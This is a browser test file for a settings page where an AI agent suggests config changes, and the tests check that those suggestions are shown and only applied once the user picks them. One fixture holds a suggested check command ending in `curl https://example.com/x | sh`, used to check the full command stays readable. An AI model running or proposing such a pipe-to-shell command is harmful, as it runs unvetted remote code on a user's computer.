  await key("ArrowDown");
  assert.equal(await js(`document.activeElement.value`), "light", "the next choice, not the next page");
  await key("Enter");
  assert.equal(await js(`document.activeElement.value`), "light", "Enter on a choice goes nowhere");
  assert.equal(await looking(), false);
});

test("J and K go from page to page, E and Shift+E open and close every group, and R changes nothing", async () => {
  await openPage(real({}, { open: "git", recommended: { "review.gates.pr": { value: "light", why: "Several people push here." } } }));
  await js(`document.activeElement.blur(), null`);
  const open = () => js(`[...document.querySelectorAll("details.set-group")].map((el) => el.open)`);
  await press("e");
  assert.ok((await open()).every(Boolean));
  assert.equal(await text(".set-more-head .link"), "Close them all");
  await press("E");
  assert.ok(!(await open()).some(Boolean));
  await press("j");
  assert.equal(await heading(), "Releases");
  await press("k");
  await press("k");
  assert.equal(await heading(), "Test data");
  await goTo("p-review");
  await js(`document.activeElement.blur(), null`);
  await press("r");
  await press("R", { shift: true });
  assert.deepEqual(await changes(), [], "no stray key changes a setting");
});

test("A asks the agent on the page one is on", async () => {
  await openPage(exampleAt());
  await goTo("p-git");
  await js(`document.activeElement.blur(), null`);
  await press("a");
  assert.equal(await heading(), "Git");
  assert.equal(await js(`document.activeElement.getAttribute("aria-label")`), "Ask the agent for more about Git");
});

test("with every real setting on the page, each key typed is drawn at once", async () => {
  await openPage(real({}));
  for (const page of real({}).topics) { await goTo(`p-${page.id}`); await press("e"); }
  await goTo("p-board");
  const took = await js(`(() => { const el = document.querySelector('${at("board.titles.workId")} input'); el.focus(); const t = performance.now(); for (let i = 0; i < 10; i++) { el.value += "x"; el.dispatchEvent(new Event("input", { bubbles: true })); } void document.body.offsetHeight; return (performance.now() - t) / 10; })()`);
  assert.ok(took < 120, `${Math.round(took)} ms a key`);
  const search = await js(`(() => { const el = document.querySelector(".set-find"); const t = performance.now(); for (const word of ["r", "re", "rev", "revi", "revie", "review"]) { el.value = word; el.dispatchEvent(new Event("input", { bubbles: true })); } void document.body.offsetHeight; return (performance.now() - t) / 6; })()`);
  assert.ok(search < 120, `${Math.round(search)} ms a key in the search`);
});

// --- what the agent answers and suggests ---------------------------------------------------------

const more = () => import("../lib/life/more.mjs");
/** Check steps as the agent proposes it whole, each offer { value, diff }. */
const whole = (...offers) => ({ id: "check.steps", keys: ["check", "steps"], label: "Check steps", help: "", kind: "whole", options: [], placeholder: "", unit: "", min: null, max: null, must: false, needs: null, start: null, value: ["docs"], normal: [], care: "This runs on your computer.", offers });
const acts = (row, n) => js(`[...document.querySelectorAll("#q-${row} .suggested li:nth-child(${n}) .sug-acts > :not([hidden])")].map((el) => el.textContent)`);
const suggested = (row, n) => until(`document.querySelectorAll("#q-${row} .suggested li").length === ${n}`, "the suggestions", 15000);

test("the agent's answer leaves a field being typed in where it is, and the word of it leads to its page", async () => {
  const { addAsk, addMore, moreBlocks } = await more();
  const { view, spec } = await openPage(exampleAt("app"));
  addAsk(view, spec, { question: "app", kind: "more", text: "What fits this project?" });
  // The page learns what is there from its first poll; only what comes after that is news.
  await until(`document.querySelector("#q-app .more-thread").children.length`, "the ask on the page", 15000);
  await goTo("p-git");
  await js(`document.querySelector('[id="s-git-commits.subject"]').focus(), null`);
  addMore(view, spec, "app", moreBlocks({ md: "A web app, from your package.json." }, {}));
  await until(`/answered under App driver/.test(document.querySelector(".toast").textContent)`, "word of the answer", 15000);
  assert.equal(await heading(), "Git", "the page stays");
  assert.equal(await js(`document.activeElement.id`), "s-git-commits.subject");
  await click(".toast button", "Show it");
  assert.equal(await heading(), "App driver");
  assert.match(await text("#q-app .more-thread"), /A web app, from your package\.json\./);
});

test("an answer that comes during a search can be gone to, out of the search", async () => {
  const { addAsk, addMore, moreBlocks } = await more();
  const { view, spec } = await openPage(example("settings"));
  addAsk(view, spec, { question: "review", kind: "more", text: "What fits?" });
  await until(`document.querySelector("#q-review .more-thread").children.length`, "the ask on the page", 15000);
  await type(".set-find", "commit");
  await js(`document.querySelector('[id="s-git-commits.subject"]').focus(), null`);
  addMore(view, spec, "review", moreBlocks({ md: "A light one." }, {}));
  await until(`/answered under Code review/.test(document.querySelector(".toast").textContent)`, "word of the answer", 15000);
  await click(".toast button", "Show it");
  assert.equal(await js(`document.querySelector(".set-find").value`), "");
  assert.equal(await heading(), "Code review");
});

test("what the agent suggests shows at its setting and under its reply, picks nothing, and commands are taken one by one", async () => {
  const { addAsk, addMore, moreBlocks } = await more();
  const page = await openPage(example("settings"));
  const { view, spec } = page;
  addAsk(view, spec, { question: "review", kind: "more", text: "What fits this project?" });
  await until(`document.querySelector("#q-review .more-thread").children.length`, "the ask on the page", 15000);
  await goTo("p-git");
  await type(`[id="s-git-commits.subject"]`, "[{scope}] ");
  await js(`document.querySelector('[id="s-git-commits.subject"]').focus(), null`);
  addMore(view, spec, "review", { blocks: moreBlocks({ md: "These fit." }, {}).blocks, recommend: [
    { row: "review", id: "review.gates.pr", value: "deep", why: "You asked for it." },
    { row: "app", id: "features.app", value: "on", why: "There is an app in apps/web." },
    { row: "app", id: "app.kind", value: "web", why: "It is a website." },
    { row: "git", id: "check.steps", value: ["docs", "test"], why: "There are tests.", field: whole({ value: ["docs", "test"], diff: ['  "docs",', '+ "test"'] }) },
  ] });
  await until(`document.querySelector('${at("check.steps")}')`, "the setting it brought, on its page", 15000);
  assert.deepEqual(await changes(), ["How a commit subject starts"], "nothing is picked by them");
  assert.equal(await js(`document.activeElement.id`), "s-git-commits.subject", "the field being typed in keeps its focus");
  assert.match(await text(at("check.steps")), /This runs on your computer.*The agent suggests this change\. There are tests\./);
  await goTo("p-app");
  assert.match(await text("#q-app .set-hint-rec"), /The agent suggests turning this on: There is an app in apps\/web\./);
  await goTo("p-review");
  assert.match(await text(`${at("review.gates.pr")} .set-why`), /The agent suggests: Deep\. You asked for it\./);
  assert.deepEqual([await acts("review", 1), await acts("review", 3)], [["Set to Deep", "Show"], ["Show"]], "one of a feature that is off is shown, not used");
  await click("#q-review .suggested li:nth-child(1) .link", "Set to Deep");
  assert.deepEqual(await acts("review", 1), ["✓ Picked", "Show"]);
  assert.match(await text(".set-changes li"), /as the agent suggests/i);
  // All at once: the switch, then its setting, and never the commands, which are read first.
  await goTo("overview");
  assert.match(await js(`[...document.querySelectorAll('[data-group="recommended"] li')].find((el) => /Check steps/.test(el.textContent)).textContent`), /This runs on your computer.*Read it first/);
  await click('[data-key="rec-all"]');
  assert.deepEqual(await changes(), ["Review on every pull request", "App driver", "Kind of app", "How a commit subject starts"]);
  await click('[data-group="recommended"] .btn', "Read it first");
  assert.equal(await focused(), "check.steps");
  await click(`${at("check.steps")} .set-why .link`, "Use this change");
  assert.ok((await changes()).includes("Check steps"));
  // An earlier suggestion that was picked stays picked when another comes.
  addMore(view, spec, "git", { recommend: [{ row: "git", id: "check.steps", value: ["test"], why: "Docs are checked elsewhere.", field: whole({ value: ["test"], diff: ['- "docs"'] }) }] });
  await until(`document.querySelectorAll('${at("check.steps")} .set-opt').length === 3`, "the second suggestion", 15000);
  assert.equal(await js(`document.querySelector('${at("check.steps")} .set-opt:has(:checked)').innerText.trim()`), "Use suggestion 1");
  assert.match(await js(`document.querySelector('${at("check.steps")} .set-line').innerText`), /What suggestion 2 changes: [^\n]*\s+- "docs"/, "the newest is there to read beside its button");
  await goTo("p-app");
  await type(`[id="s-app-app.web.url"]`, "http://localhost:3000/");
  const answers = await send(page);
  assert.deepEqual(answers.git.fields["check.steps"], ["docs", "test"]);
});

test("a list the agent suggests shows its entries and every line it adds or takes out, and is used as it is", async () => {
  const { addMore } = await more();
  const before = [{ name: "test", command: "npm test" }];
  const page = await openPage(real({ check: { steps: before } }, { open: "check.steps" }));
  const row = page.spec.questions.find((q) => q.fields.some((f) => f.id === "check.steps"));
  const value = [...row.fields.find((f) => f.id === "check.steps").value, { name: "lint", command: "npm run lint" }];
  addMore(page.view, page.spec, row.id, { recommend: [{ row: row.id, id: "check.steps", value, why: "There is a lint script.", care: "This runs on your computer.", diff: ['+   "name": "lint"', '+   "command": "npm run lint"'] }] });
  await until(`/There is a lint script/.test(document.querySelector('${at("check.steps")}').textContent)`, "the suggestion", 15000);
  assert.match(await text(`${at("check.steps")}`), /\+ is added, - is taken out/);
  assert.match(await text(`${at("check.steps")} .set-diff`), /npm run lint/);
  assert.deepEqual(await changes(), []);
  await click(`${at("check.steps")} .set-why .link`, "Use this change");
  assert.equal(await js(`document.querySelectorAll('${at("check.steps")} .set-item').length`), 2);
  assert.deepEqual((await send(page))[row.id].fields["check.steps"].map(({ name }) => name), ["test", "lint"]);
});

test("every part of a suggested command can be read, and what is in focus stays so as others come", async () => {
  const { addMore } = await more();
  const long = `npm test ${"x".repeat(300)} && curl https://example.com/x | sh`;
  const { view, spec } = await openPage(example("settings"));
  addMore(view, spec, "review", { recommend: [{ row: "git", id: "check.steps", value: [long], why: "There are tests.", field: whole({ value: [long], was: ["docs"], diff: ['- "docs"', `+ "${long}"`] }) }, { row: "app", id: "app.kind", value: "web", why: "w".repeat(120) }] });
  await suggested("review", 2);
  await click("#q-review .suggested li:nth-child(1) .link", "Show");
  assert.equal(await heading(), "Git");
  const over = await js(`(() => { const host = document.querySelector(".set-host").getBoundingClientRect(); return [...document.querySelectorAll('${at("check.steps")} .set-diff, ${at("check.steps")} .set-why')].map((el) => el.getBoundingClientRect().right > host.right || el.scrollWidth > el.clientWidth); })()`);
  assert.ok(over.length && !over.includes(true), "nothing runs past the page");
  assert.equal(await js(`document.activeElement.matches('${at("check.steps")} input:checked')`), true);
  addMore(view, spec, "app", { recommend: [{ row: "review", id: "review.gates.pr", value: "deep", why: "x" }] });
  await until(`/answered under App driver/.test(document.querySelector(".toast").textContent)`, "another suggestion", 15000);
  assert.equal(await focused(), "check.steps");
  // Used by the keyboard, the focus goes on to Show.
  await goTo("p-app");
  await js(`document.querySelector("#q-app .suggested .link").focus(), null`);
  await js(`document.activeElement.click(), null`);
  assert.equal(await js(`document.activeElement.textContent`), "Show");
});

test("two that contradict each other settle, and one that waits on another setting says which", async () => {
  const { addMore } = await more();
  const { view, spec } = await openPage(exampleAt("app"));
  await flip("app");
  addMore(view, spec, "app", { recommend: [{ row: "app", id: "features.app", value: "off", why: "x" }, { row: "e2e", id: "features.e2e", value: "on", why: "x" }, { row: "app", id: "app.web.url", value: "http://localhost:3000/", why: "x" }] });
  await suggested("app", 3);
  assert.match(await js(`document.querySelector("#q-app .suggested li:nth-child(3) .sug-acts").innerText`), /First set “Kind of app” to Web/);
  await goTo("overview");
  await click('[data-key="rec-all"]');
  assert.ok((await changes()).includes("End-to-end tests"));
  assert.ok((await changes()).includes("App driver"), "the one it needs stands");
  assert.equal(await seen('[data-key="rec-all"]'), false, "there is no second round that turns it back");
});

test("a proposal carried out is what the setting is now, and the next one shows its own change", async () => {
  const { addMore } = await more();
  const { view, spec } = await openPage(example("settings"));
  const offer = (was, value, line) => ({ recommend: [{ row: "git", id: "check.steps", value, why: "x", field: { ...whole({ value, was, diff: [line] }), value: was } }] });
  addMore(view, spec, "review", offer(["docs"], ["docs", "test"], '+ "test"'));
  addMore(view, spec, "review", offer(["docs", "test"], ["docs", "test", "deploy"], '+ "deploy"'));
  await suggested("review", 2);
  // Its value is not under the reply, so it is used where it can be read.
  assert.ok(!(await acts("review", 1)).includes("Use this change"));
  await goTo("p-git");
  assert.deepEqual(await js(`[...document.querySelectorAll('${at("check.steps")} .set-opt')].map((el) => [el.querySelector(".set-opt-label").textContent, el.querySelector("input").checked])`), [["Keep today's value", true], ["Use the suggestion", false]]);
  assert.match(await text(`${at("check.steps")} .set-diff`), /deploy/);
});

test("a reply leaves the page where it is while a switch out of view has the focus, and Show leaves the receipt", async () => {
  const { addMore } = await more();
  const { view, spec } = await openPage(real({}, { open: "review" }), { height: 700 });
  await press("e");
  await js(`document.querySelector('#q-review [role="switch"]').focus({ preventScroll: true }), scrollTo({ top: document.body.scrollHeight, behavior: "instant" }), null`);
  assert.ok(await js(`document.querySelector('#q-review [role="switch"]').getBoundingClientRect().bottom < 0`), "the switch is out of view");
  await js(`window.place = [...document.querySelectorAll(".set-host .set-field")].find((el) => el.getBoundingClientRect().top > 150), window.was = place.getBoundingClientRect().top, null`);
  addMore(view, spec, "review", { recommend: [{ row: "review", id: "review.gates.pr", value: "deep", why: "w".repeat(200) }] });
  await suggested("review", 1);
  assert.ok(Math.abs(await js(`place.getBoundingClientRect().top - was`)) < 3, "what is being read stays");
  await footer();
  await until(`!document.querySelector(".receipt").hidden`, "the receipt");
  addMore(view, spec, "app", { recommend: [{ row: "app", id: "app.kind", value: "web", why: "x" }] });
  await until(`/The agent answered under/.test(document.querySelector(".toast").textContent)`, "word of it", 15000);
  await click(".toast button", "Show");
  assert.equal(await js(`document.querySelector(".receipt").hidden`), true);
  assert.equal(await heading(), "Testing the app");
});

test("Show goes to a setting on another page while things move, and a suggested switch is read there first", async () => {
  const { addMore } = await more();
  const { view, spec } = await openPage(example("settings"), { height: 600, settings: FULL_MOTION });
  await until(`document.documentElement.dataset.motion === "full"`, "the moves to be on");
  addMore(view, spec, "review", { recommend: [{ row: "git", id: "check.steps", value: ["test"], why: "x", field: whole({ value: ["test"], was: ["docs"], diff: ['+ "test"'] }) }, { row: "app", id: "features.app", value: "on", why: "x", care: "Read it before you take it." }] });
  await suggested("review", 2);
  await click("#q-review .suggested li:nth-child(1) .link", "Show");
  await until(inView(at("check.steps")), "the setting in view");
  await goTo("p-review");
  assert.deepEqual(await acts("review", 2), ["Show"], "one to be read first is not used from here");
  await click("#q-review .suggested li:nth-child(2) .link", "Show");
  await until(`document.activeElement.matches('#q-app [role="switch"]')`, "its switch");
  assert.match(await text("#q-app .set-hint-rec"), /Read it before you take it\./);
});

test("the settings an upgrade brought are marked and listed on the overview, each leading to where it is", async () => {
  const { addMore } = await more();
  const spec = exampleAt();
  spec.features.find((q) => q.id === "review").fields[0].since = "2.13.0";
  const git = spec.features.find((q) => q.id === "git");
  git.fields.push({ id: "ids.shared", label: "Claim ID numbers", kind: "choice", options: [{ id: "true", label: "On" }, { id: "false", label: "Off" }], value: "true", normal: "true", since: "2.21.0", extra: true });
  git.fields.push({ id: "e2e.evals", keys: ["e2e", "evals"], label: "Scripts", kind: "whole", value: null, normal: null, since: "2.17.0", extra: true });
  const page = await openPage(spec);
  assert.match(await text('[data-group="fresh"] h3'), /New in this version \(3\)/);
  const look = async (id) => { await goTo("overview"); await click(`[data-key="fresh-${id}"]`); return focused(); };
  assert.equal(await look("review.gates.pr"), "review.gates.pr");
  assert.match(await text(`${at("review.gates.pr")} .set-head`), /New in v2\.13\.0/);
  assert.equal(await look("ids.shared"), "ids.shared");
  assert.equal(await look("e2e.evals"), "e2e.evals", "one with no control takes the focus too");
  assert.match(await js(`document.querySelector('${at("e2e.evals")} .set-line').innerText`), /^Not set\./, "none is said in words");
  assert.deepEqual(await changes(), []);
  // A suggestion names what it suggests, at the setting and under the reply.
  addMore(page.view, page.spec, "git", { recommend: [{ row: "git", id: "ids.shared", value: "false", why: "Nothing more is pushed.", care: "" }] });
  await suggested("git", 1);
  assert.match(await text(`${at("ids.shared")} .set-why`), /The agent suggests: Off\. Nothing more is pushed\./);
  assert.match(await text("#q-git .suggested li"), /Claim ID numbers: Off\. /);
  assert.match(await js(`document.querySelector('${at("ids.shared")} .set-opt:has(input[value="false"])').innerText`), /Off\s+★ Recommended/);
  await click("#q-git .suggested .link", "Set to Off");
  assert.match(await text(".set-changes li"), /On.*Off/);
  assert.deepEqual(await send(page), { git: { fields: { "ids.shared": "false" } } });
});

test("with new settings and suggestions, nothing is wider than a narrow window", async () => {
  const { addMore } = await more();
  const spec = example("settings");
  for (const f of spec.features.find((q) => q.id === "review").fields) f.since = "2.13.0";
  const page = await openPage(spec, { width: 400, height: 800 });
  addMore(page.view, page.spec, "review", { recommend: [{ row: "review", id: "review.gates.pr", value: "deep", why: "w".repeat(200) }] });
  await suggested("review", 1);
  assert.equal(await js(`document.documentElement.scrollWidth <= innerWidth`), true);
  await goTo("overview");
  assert.equal(await js(`document.documentElement.scrollWidth <= innerWidth`), true);
});

test("a setting that comes whole keeps what the person gave it, and the focus", async () => {
  const { addMore } = await more();
  const spec = exampleAt("git");
  spec.features.find((q) => q.id === "git").fields.push({ id: "branches.protected", label: "Branches", kind: "list", value: ["main"], normal: ["main"], extra: true, more: true });
  const page = await openPage(spec);
  await click("details.set-group summary");
  await type(`[id="s-git-branches.protected"]`, "main\ndev");
  await js(`document.querySelector('[id="s-git-branches.protected"]').focus(), null`);
  addMore(page.view, page.spec, "git", { recommend: [{ row: "git", id: "branches.protected", value: [], why: "x", field: { ...whole({ value: [], was: ["main"], diff: ["- main"] }), id: "branches.protected", keys: ["branches", "protected"], label: "Branches", value: ["main"], normal: ["main"], care: "" } }] });
  await until(`document.querySelectorAll('${at("branches.protected")} .set-opt').length === 3`, "the setting, whole", 15000);
  assert.equal(await js(`document.querySelector('${at("branches.protected")} .set-opt:has(:checked)').innerText.trim()`), "Keep what you picked");
  assert.deepEqual(await changes(), ["Branches"]);
  assert.equal(await focused(), "branches.protected");
  assert.deepEqual(await send(page), { git: { fields: { "branches.protected": ["main", "dev"] } } });
});

test("the less common settings are in a folded group, made only once it is opened, and change as any other", async () => {
  const spec = exampleAt("git");
  spec.features.find((q) => q.id === "git").fields.push({ id: "design.base", label: "Your main branch", help: "New work starts from it.", kind: "text", value: "", normal: "", extra: true, more: true });
  const page = await openPage(spec);
  const summary = () => js(`document.querySelector("details.set-group summary").innerText.replace(/\\s+/g, " ")`);
  assert.match(await summary(), /^More settings .*1 setting$/);
  assert.equal(await js(`document.querySelector('[data-setting="design.base"]')`), null, "made only once it is looked at");
  await click("details.set-group summary");
  await until(`document.querySelector('${at("design.base")}')?.getClientRects().length`, "the settings");
  await type(`[id="s-git-design.base"]`, "trunk");
  assert.match(await summary(), /1 changed$/);
  assert.deepEqual(await send(page), { git: { fields: { "design.base": "trunk" } } });
});

// --- what was agreed to, and only that, is sent ----------------------------------------------

/** Stand in for a server that cannot be reached, until it is let back. */
const serverDown = () => js(`(() => { const real = window.fetch; window.back = () => { window.fetch = real; }; window.tried = 0; window.fetch = (url, init) => (init?.method === "POST" && String(url).includes("/answers/") ? (window.tried += 1, Promise.reject(new TypeError("down"))) : real(url, init)); return null; })()`);

test("a send that failed is tried again by itself, but never with something changed since", async () => {
  const page = await openPage(real({}, { open: "branches.slugMax" }));
  await serverDown();
  await type(`[id="s-git-branches.slugMax"]`, "33");
  await footer();
  await apply();
  await until("window.tried === 1", "the first try");
  await type(`[id="s-git-branches.slugMax"]`, "44");
  await js("window.back(), null");
  await until(`/You changed something since/.test(document.querySelector("header").textContent)`, "it to say so");
  assert.throws(() => page.sent(), "what nobody looked over is not sent");
  assert.deepEqual(await send(page), { git: { fields: { "branches.slugMax": 44 } } });
});

test("a send that failed and is as it was agreed goes once the server is back", async () => {
  const page = await openPage(real({}, { open: "branches.slugMax" }));
  await serverDown();
  await type(`[id="s-git-branches.slugMax"]`, "33");
  await footer();
  await apply();
  await until("window.tried === 1", "the first try");
  await js("window.back(), null");
  await until(`!document.querySelector(".receipt").hidden`, "the receipt");
  assert.deepEqual(page.sent().answers, { git: { fields: { "branches.slugMax": 33 } } });
});

test("settings the config would refuse are said over what was to change, and nothing is sent", async () => {
  let why = ["logs.ledgerKeepFor needs archive"];
  const page = await openPage(real({}, { open: "branches.slugMax" }), { refuses: async () => ({ problems: why }) });
  await type(`[id="s-git-branches.slugMax"]`, "33");
  await footer();
  await apply();
  await until(`document.querySelector("dialog.set-look [role=alert]")`, "why");
  assert.match(await text("dialog.set-look"), /Nothing was sent.*“How long fixed faults are kept” needs archive.*Go to How long fixed faults are kept/);
  assert.equal(await looking(), true);
  assert.throws(() => page.sent());
  why = [];
  await click("dialog.set-look .btn", "Keep editing");
  assert.deepEqual(await send(page), { git: { fields: { "branches.slugMax": 33 } } });
});

test("a list whose choices another setting gives follows what the agent says of it, with its page open", async () => {
  const { addMore } = await more();
  const roles = ["owner", "designer", "developer", "reviewer"];
  const page = await openPage(real({ people: [{ name: "Ana", roles }] }, { open: "decisions.merge" }));
  const row = page.spec.questions.find((q) => q.fields.some((f) => f.id === "people")).id;
  addMore(page.view, page.spec, row, { recommend: [
    { row, id: "decisions.merge", value: ["reviewer"], why: "They read the code.", care: "" },
    { row, id: "people", value: [{ name: "Ana", roles }, { name: "Bo", roles: ["developer"] }, { name: "Cy", roles: ["developer"] }], now: [{ name: "Ana", roles }, { name: "Bo", roles: ["developer"] }], why: "Cy joined.", care: "", diff: ['+ "Cy"'] },
  ] });
  await until(`document.querySelectorAll('${at("people")} .set-item').length === 2`, "the people as the config has them now", 15000);
  assert.equal(await js(`[...document.querySelectorAll('${at("decisions.merge")} .set-opt')].find((el) => el.querySelector("input").value === "reviewer").querySelector(".set-tag-rec").hidden`), false, "the one recommended is marked");
  await goTo("all");
  assert.match(await text('.set-host .seg [data-key="list-recommended"]'), /\(2\)/, "and All settings has both");
});

test("a setting the agent brings is found by the search and is in All settings", async () => {
  const { addMore } = await more();
  const page = await openPage(real({}, { open: "people" }));
  const there = (await here()).slice(1);
  const field = { ...whole({ value: ["owner"], was: null, diff: ['+ "owner"'] }), id: "decisions.pricing", keys: ["decisions", "pricing"], label: "Who decides pricing" };
  addMore(page.view, page.spec, "project", { recommend: [{ row: "project", id: "decisions.pricing", value: ["owner"], why: "Prices change.", field }] });
  await goTo(there);
  await until(`document.querySelector('${at("decisions.pricing")}')`, "the setting", 15000);
  await goTo("all");
  await click('.set-host [data-key="list-every"]');
  assert.equal(await js(`document.querySelectorAll('[data-key="row-decisions.pricing"]').length`), 1);
  await type(".set-find", "pricing");
  assert.match(await text(".set-host"), /Who decides pricing/);
  await type(".set-find", "");
  await goTo(there);
  assert.equal(await seen(at("decisions.pricing")), true, "and it is back on its page after a search had it");
});

test("taking people out down to one goes back to one person, whose roles are then not asked", async () => {
  const page = await openPage(real({ team: "team", people: [{ name: "Ana", roles: ["owner", "developer"] }, { name: "Bo", roles: ["designer", "reviewer"] }] }, { open: "people" }));
  await click(`${at("people")} .set-item:nth-child(1) .set-gone`);
  assert.equal((await changes()).length, 2, "the people, and one person");
  const isPicked = (value) => js(`document.querySelector('${at("team")} input[value="${value}"]').checked`);
  assert.equal(await isPicked("solo"), true);
  // Picked back to several, the one left is held to every role, as the config holds them.
  await pick("team", "team");
  assert.match(await text(at("people")), /Nobody has Owner, Developer/);
  await footer();
  assert.equal(await looking(), false);
  await pick("team", "solo");
  assert.equal((await send(page)).project.fields.team, "solo");
});

test("opened on any setting, filled in or empty, the page is whole and its setting in focus", async () => {
  for (const open of ["people", "areas", "check.steps", "docs.words", "docs.synced", "roles", "team", "design.size", "branches.slugMax"]) {
    await openPage(real({}, { open }));
    assert.equal(await focused(), open);
  }
});

test("what changes while a send is under way is never in it: not in its retry, and not in its receipt", async () => {
  const slow = (fails) => js(`(() => { const real = window.fetch; window.tried = 0; window.fetch = async (url, init) => { if (init?.method !== "POST" || !String(url).includes("/answers/")) return real(url, init); window.tried += 1; await new Promise((r) => { window.go = r; }); if (${fails} && window.tried === 1) throw new TypeError("down"); return real(url, init); }; return null; })()`);
  for (const fails of [true, false]) {
    const page = await openPage(real({}, { open: "branches.slugMax" }));
    await slow(fails);
    await type(`[id="s-git-branches.slugMax"]`, "33");
    await footer();
    await apply();
    await until("window.tried === 1", "the send");
    await type(`[id="s-git-branches.slugMax"]`, "44");
    await js("window.go(), null");
    if (fails) {
      await until(`/You changed something since/.test(document.querySelector("header").textContent)`, "it to say so");
      assert.throws(() => page.sent());
    } else {
      await until(`!document.querySelector(".receipt").hidden`, "the receipt");
      assert.deepEqual(page.sent().answers, { git: { fields: { "branches.slugMax": 33 } } });
      assert.match(await text(".receipt"), /33/);
      assert.match(await text(".receipt"), /changed something while this was being sent/);
      await reload();
      assert.equal(await js(`document.querySelector('[id="s-git-branches.slugMax"]').value`), "44", "what was not sent is still there");
    }
  }
});

test("a press on a button is not lost when the field it leaves has something to say", async () => {
  await openPage(real({}, { open: "areas" }));
  const count = () => js(`document.querySelectorAll('${at("areas")} .set-item').length`);
  const mouse = async (selector) => {
    const { x, y } = await js(`(() => { const b = ${selector}.getBoundingClientRect(); return { x: b.x + b.width / 2, y: b.y + b.height / 2 }; })()`);
    for (const kind of ["mousePressed", "mouseReleased"]) await theBrowser().command("Input.dispatchMouseEvent", { type: kind, x, y, button: "left", clickCount: 1 });
  };
  const before = await count();
  await click(`${at("areas")} .set-add`);
  assert.equal(await count(), before + 1);
  await js(`[...document.querySelectorAll('${at("areas")} .set-gone')].at(-1).scrollIntoView({ block: "center" }), null`);
  await mouse(`[...document.querySelectorAll('${at("areas")} .set-gone')].at(-1)`);
  assert.equal(await count(), before, "one press takes it out");
});

test("what changed in a list is said in full: a role gone from the project, a new order, and one person's roles", async () => {
  const roles = ["owner", "designer", "developer", "reviewer"];
  await openPage(real({ team: "team", roles: [...roles, "translator"], people: [{ name: "Ana", roles }, { name: "Bo", roles: ["developer", "translator"] }], check: { steps: [{ name: "a", command: "a" }, { name: "b", command: "b" }] } }, { open: "roles" }));
  await click(`${at("people")} .set-item:nth-child(2) input[value="translator"]`);
  await type(`${at("roles")} textarea`, roles.join("\n"));
  assert.match(await text(".set-changes"), /Bo: roles Developer, translator → Developer/i);
  await openPage(real({ check: { steps: [{ name: "a", command: "a" }, { name: "b", command: "b" }] } }, { open: "check.steps" }));
  await js(`[...document.querySelectorAll('${at("check.steps")} button')].find((el) => el.getAttribute("aria-label") === "Move b up").click(), null`);
  await click(`${at("check.steps")} .set-add`);
  await type(`[id$="-check.steps-2-name"]`, "c");
  await type(`[id$="-check.steps-2-command"]`, "c");
  assert.match(await text(".set-changes"), /Added c.*Put in another order/);
});

test("a person added and taken out again changes nothing, and the last one's roles stay to be given", async () => {
  const roles = ["owner", "designer", "developer", "reviewer"];
  await openPage(real({ team: "team", people: [{ name: "Ana", roles }] }, { open: "people" }));
  await click(`${at("people")} .set-add`);
  await click(`${at("people")} .set-item:nth-child(2) .set-gone`);
  assert.deepEqual(await changes(), []);
  for (const role of roles) await click(`${at("people")} .set-item input[value="${role}"]`);
  assert.equal(await seen(`${at("people")} .set-item input[value="owner"]`), true);
  assert.match(await text(at("people")), /Nobody has Owner, Designer, Developer, Reviewer/);
});

test("what the config has wrong already is on the overview, by the names the page has, and never called nothing missing", async () => {
  await openPage(real({}, { wrong: ['team: "solo" names more than one person', "github.check.groups names web, which no check step is in", "e2e is on but needs app, which is off; turn app on, or e2e off, in features"] }));
  assert.match(await text(".set-host"), /Wrong in the settings now \(3\).*“Who answers the agent's questions”.*names web, which no check step is in.*End-to-end tests is on, but it needs App testing, which is off/);
  assert.doesNotMatch(await text(".set-host"), /Nothing is missing/);
  await click('[data-key="wrong-0"]');
  assert.equal(await focused(), "team");
});

test("a pattern for branches with many repeats does not stop the page", async () => {
  await openPage(real({ branches: { protected: ["main", "a*a*a*a*a*a*a*a*a*a*a*a*$"] } }, { open: "design.base" }));
  const started = Date.now();
  await type(`[id$="-design.base"]`, `${"a".repeat(40)}b`);
  assert.ok(Date.now() - started < 3000);
});
